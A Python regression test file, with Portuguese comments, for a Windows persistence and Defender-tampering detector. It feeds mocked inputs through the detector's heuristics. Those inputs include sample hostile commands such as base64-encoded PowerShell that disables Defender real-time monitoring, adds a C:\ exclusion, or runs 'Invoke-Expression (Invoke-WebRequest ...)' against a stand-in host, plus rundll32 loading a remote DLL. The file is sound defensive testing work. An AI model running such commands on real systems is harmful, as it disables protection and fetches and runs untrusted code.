"""Regressões de precisão: nenhuma amostra é executada e não há mutações reais."""
import base64
from unittest.mock import patch
import protecao as p

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
SEARCH = r"C:\Windows\System32\SearchProtocolHost.exe"
RUNDLL = r"C:\Windows\System32\rundll32.exe"

def enc(texto):
    return "-NoProfile -NonInteractive -EncodedCommand "+base64.b64encode(texto.encode("utf-16-le")).decode()

def tarefa(exe,args,pasta="\\Microsoft\\Windows\\ApplicationData\\"):
    return {"nome":"CleanupTemporaryState","pasta":pasta,"estado":"Ready","acoes":[
        {"exe":exe,"args":args,"cwd":"","classe":"MSFT_TaskExecAction"}]}

def testar():
    # Não é allowlist: nome do Windows nunca neutraliza um caminho/argumento suspeito.
    for exe,args in [
        (SEARCH,r"C:\Users\Ana\AppData\Local\Temp\WindowsSearch"),
        (PS,enc("Get-Date")),
        (PS,enc("Get-Date").replace("-NonInteractive ","")),
        (PS,enc("Get-MpPreference")),
        (RUNDLL,r"Windows.Storage.ApplicationData.dll,CleanupTemporaryState %LOCALAPPDATA%\Temp"),
        (r"C:\Program Files\Tool\app.exe",r"--cache C:\Temp\debug_tool"),
    ]:
        sinais=p._suspeita(exe,args)
        assert sinais and p._risco(sinais)=="Revisão",(exe,args,sinais)
    assert not p._suspeita(r"C:\Program Files\debug_toolkit\normal.exe","")
    assert not p._suspeita(SEARCH,"")
    for exe,args in [
        (r"C:\Users\Ana\AppData\Local\Temp\SearchProtocolHost.exe",""),
        (r"C:\ProgramData\GuardJava_net5\PiloMeta.exe",""),
        (r"C:\ProgramData\MSVS_x86\x.exe",""),
        (PS,enc("Set-MpPreference -DisableRealtimeMonitoring $true")),
        (PS,enc("Add-MpPreference -ExclusionPath 'C:\\'")),
        (PS,"-EncodedCommand !"),
        (PS,"-EncodedCommand"),
        (PS,enc("Get-Date")+"!"),
        ("cmd.exe","/c powershell.exe "+enc("Set-MpPreference -DisableRealtimeMonitoring $true")),
        (PS,"-EncodedCommand "+"A"*65540),
        (PS,r"-WindowStyle Hidden -Command C:\Users\Ana\AppData\Local\Temp\a.ps1"),
        (PS,"-Command 'Invoke-Expression (Invoke-WebRequest https://example.invalid)'"),
        (RUNDLL,r"C:\Users\Ana\AppData\Local\Temp\a.dll,Entry"),
        (RUNDLL,"https://example.invalid/a.dll"),
    ]:
        sinais=p._suspeita(exe,args)
        assert sinais and p._risco(sinais)=="Atenção",(exe,sinais)
    # Mesmo pasta Microsoft não oculta ameaça, e não autoriza mutação automática.
    a,_=p._tarefa_achado(tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp"))
    assert a.risco=="Revisão" and not a.acao
    a,_=p._tarefa_achado(tarefa(PS,enc("Set-MpPreference -DisableRealtimeMonitoring $true")))
    assert a.risco=="Atenção" and not a.acao
    a,_=p._tarefa_achado(tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp","\\"))
    assert a.risco=="Revisão" and not a.acao
    with patch.object(p,"_json") as json_call:
        try:p.corrigir_tarefa(a)
        except ValueError:pass
        else:raise AssertionError("Correção de indício fraco permitida")
        json_call.assert_not_called()
    a,_=p._tarefa_achado(tarefa(r"C:\Temp\teste.exe","","\\"))
    assert a.risco=="Atenção" and a.acao=="tarefa"
    # O coletor exclui somente o próprio processo por PID (não todo PowerShell).
    assert "Where-Object {$_.ProcessId -ne $PID}" in p.PERSISTENCIA_PS
    r={"status":{"AntivirusEnabled":False},"pref":{"path":["D:\\"],"process":[],"ext":[]},"erros":[]}
    assert all(x.risco=="Alto" for x in p.achados_estado(r))
    proc={"Name":"powershell.exe","ExecutablePath":PS,"CommandLine":enc("Get-Date"),
          "ProcessId":123,"Criacao":"2026-01-01T12:00:00.0000000Z"}
    dados={"tarefas":[tarefa(RUNDLL,r"%LOCALAPPDATA%\Temp")],
           "processos":[proc,dict(proc,ProcessId=124,CommandLine=enc("Set-MpPreference -DisableRealtimeMonitoring $true"))],
           "wmi":[{"Name":"Revisão WMI","CommandLineTemplate":"exemplo"}],
           "ameacas":[{"IsActive":True,"ThreatID":123,"ThreatName":"Amostra simulada"}],"erros":[]}
    confirmado=p.Achado("arquivo",r"C:\ProgramData\x.dll","Confirmado","Hash conhecido","Amostra simulada")
    with patch.object(p,"estado",return_value=r),patch.object(p,"persistencia",return_value=dados),patch.object(p,"_filhos",return_value=[]),patch.object(p,"_auditar_hashes",return_value=([confirmado],1,True)) as hashes:
        achados,erros,n,_=p.auditar()
        assert n==1 and erros and confirmado in achados
        assert any(x.tipo=="ameaca" and x.risco=="Alto" for x in achados)
        assert any(x.tipo=="wmi" and x.risco=="Atenção" for x in achados)
        processos=[x for x in achados if x.tipo=="processos"]
        assert len(processos)==2 and {x.risco for x in processos}=={"Revisão","Atenção"}
        assert len({x.chave for x in processos})==2
        assert PS in hashes.call_args.args[0]
        assert any(x.tipo=="tarefa" and x.risco=="Revisão" for x in achados)
        with patch.object(p,"_json",return_value={"ativo":True}) as revalidar:
            assert "ainda presente" in p.verificar(processos[0])
            assert "CreationDate" in revalidar.call_args.args[0] and "ProcessId" in revalidar.call_args.args[0]
    from types import SimpleNamespace
    sha=next(iter(p.IOC))
    with patch.object(p,"_regular",return_value=SimpleNamespace(st_size=1)),patch.object(p,"_hash",return_value=sha),patch.object(p,"_subpasta",return_value=True):
        found,n,partial=p._auditar_hashes([r"C:\ProgramData\amostra.dll"])
        assert n==1 and not partial and found[0].risco=="Confirmado" and found[0].acao=="arquivo"
    # Validação em camadas, sem executar binários ou depender do Defender real.
    pai=r"C:\Windows\System32\SearchIndexer.exe"
    parent={"Name":"SearchIndexer.exe","ExecutablePath":pai,"CommandLine":f'"{pai}" /Embedding',
            "ProcessId":100,"ParentProcessId":4,"Criacao":"2026-01-01T12:00:00.0000000Z"}
    cmd=(f'"{SEARCH}" '+r'Global\UsGthrFltPipeMssGthrPipe14_ Global\UsGthrCtrlFltPipeMssGthrPipe14 1 -2147483646 '
         +r'"Software\Microsoft\Windows Search" "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT; MS Search 4.0 Robot)" '
         +r'"C:\ProgramData\Microsoft\Search\Data\Temp\usgthrsvc" "DownLevelDaemon"')
    child={"Name":"SearchProtocolHost.exe","ExecutablePath":SEARCH,"CommandLine":cmd,
           "ProcessId":101,"ParentProcessId":100,"Criacao":"2026-01-01T12:01:00.0000000Z"}
    ident=SimpleNamespace(st_dev=1,st_ino=2,st_size=100,st_mtime_ns=3,st_ctime_ns=4)
    subject="CN=Microsoft Windows, O=Microsoft Corporation, L=Redmond, S=Washington, C=US"
    valid={"assinaturas":[{"caminho":x,"status":"Valid","subject":subject} for x in (SEARCH,pai)],
           "processos":[parent,child]}
    dados={"tarefas":[],"servicos":[],"inicio":[],"wmi":[],"processos":[parent,child],"ameacas":[],"eventos":[],"erros":[]}
    import os
    with patch.dict(os.environ,{"SystemRoot":r"C:\Windows","ProgramData":r"C:\ProgramData"}),patch.object(p,"estado",return_value=r),patch.object(p,"persistencia",return_value=dados),patch.object(p,"_filhos",return_value=[]),patch.object(p,"_regular",return_value=ident),patch.object(p,"_hash",return_value="a"*64),patch.object(p,"_assinaturas_search",return_value=valid) as assinatura:
        assert p._contexto_search(child,{100:parent})
        assert p._contexto_search(dict(child,CommandLine=cmd+' "1"'),{100:parent})
        resultado=p.auditar()
        assert len(resultado)==4 and resultado.revisoes_descartadas
        assert not any(x.tipo=="processos" for x in resultado[0])
        assert any(x.tipo=="exclusao" for x in resultado[0])
        assinatura.assert_called_once()
        for novo in (dict(child,CommandLine=cmd+r' C:\Temp\estranho.dll'),
                     dict(child,CommandLine=cmd.replace("Pipe14 ","Pipe15 ")),
                     dict(child,ExecutablePath=r"C:\Temp\SearchProtocolHost.exe"),
                     dict(child,ParentProcessId=999),dict(child,Criacao=parent["Criacao"])):
            assert p._contexto_search(novo,{100:parent}) is None
        for resposta in (dict(valid,assinaturas=[dict(valid["assinaturas"][0],status="NotSigned"),valid["assinaturas"][1]]),
                         dict(valid,assinaturas=[dict(valid["assinaturas"][0],subject="CN=Outro"),valid["assinaturas"][1]]),
                         dict(valid,processos=[parent,dict(child,Criacao="2026-01-02T12:01:00Z")])):
            assinatura.return_value=resposta
            assert any(x.tipo=="processos" for x in p.auditar()[0])
        assinatura.side_effect=TimeoutError()
        assert any(x.tipo=="processos" for x in p.auditar()[0])
        assinatura.side_effect=None;assinatura.return_value=valid
        for ameacas in (None,[{"IsActive":True,"ThreatID":1}]):
            assinatura.reset_mock();dados["ameacas"]=ameacas
            assert any(x.tipo=="processos" for x in p.auditar()[0])
            assinatura.assert_not_called()
        dados["ameacas"]=[]
        with patch.object(p,"_hash",return_value=sha):
            resultado=p.auditar()
            assert any(x.risco=="Confirmado" for x in resultado[0])
            assert any(x.tipo=="processos" for x in resultado[0])
        with patch.object(p,"_hash",return_value=None):
            assert any(x.tipo=="processos" for x in p.auditar()[0])
    print("Proteção: sinais isolados, sinais fortes, identidade, correções e IOC aprovados.",flush=True)

if __name__=="__main__":
    testar()
